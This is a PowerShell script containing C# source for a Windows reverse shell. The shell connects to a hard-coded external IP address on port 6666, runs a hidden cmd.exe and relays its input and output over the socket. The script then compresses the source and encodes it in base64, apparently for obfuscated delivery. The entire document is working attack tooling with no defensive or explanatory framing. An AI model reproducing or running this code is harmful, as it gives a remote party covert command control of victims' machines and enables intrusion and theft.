$csharpCode = @"
using System;
using System.Net.Sockets;
using System.IO;
using System.Diagnostics;
using System.Threading;

namespace Rev
{
    public class Program
    {
        public static void Main(string[] args)
        {
            string host = "82.115.7.144";
            int port = 6666;

            try
            {
                using (var client = new TcpClient(host, port))
                using (var stream = client.GetStream())
                {
                    var process = new Process
                    {
                        StartInfo = new ProcessStartInfo
                        {
                            FileName = "cmd.exe",
                            Arguments = "/K chcp 65001",
                            UseShellExecute = false,
                            RedirectStandardInput = true,
                            RedirectStandardOutput = true,
                            RedirectStandardError = true,
                            CreateNoWindow = true,
                            StandardOutputEncoding = System.Text.Encoding.UTF8,
                            StandardErrorEncoding = System.Text.Encoding.UTF8
                        }
                    };


                    var outputThread = new Thread(() => CopyStream(process.StandardOutput.BaseStream, stream));
                    var errorThread = new Thread(() => CopyStream(process.StandardError.BaseStream, stream));
                    var inputThread = new Thread(() => CopyStream(stream, process.StandardInput.BaseStream));

                    outputThread.Start();
                    errorThread.Start();
                    inputThread.Start();

                    outputThread.Join();
                    errorThread.Join();
                    inputThread.Join();

                    process.WaitForExit();
                }
            }
            catch (Exception ex) 
            {
                File.WriteAllText("error.log", ex.ToString());
            }

        }

        private static void CopyStream(Stream source, Stream destination)
        {
            var reader = new StreamReader(source, System.Text.Encoding.GetEncoding(866));
            var writer = new StreamWriter(destination, System.Text.Encoding.UTF8) { AutoFlush = true };

            try
            {
                char[] buffer = new char[8192];
                int charsRead;
                while ((charsRead = reader.Read(buffer, 0, buffer.Length)) > 0)
                {
                    writer.Write(buffer, 0, charsRead);
                }
            }
            catch { }
        }

    }
}
"@

$ms = New-Object System.IO.MemoryStream
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Compress)
$sw = New-Object System.IO.StreamWriter($cs)
$sw.Write($csharpCode)
$sw.Flush() 
$sw.Dispose()
$cs.Dispose()

$compressed = [Convert]::ToBase64String($ms.ToArray())
Write-Host "COPY"
Write-Host $compressed
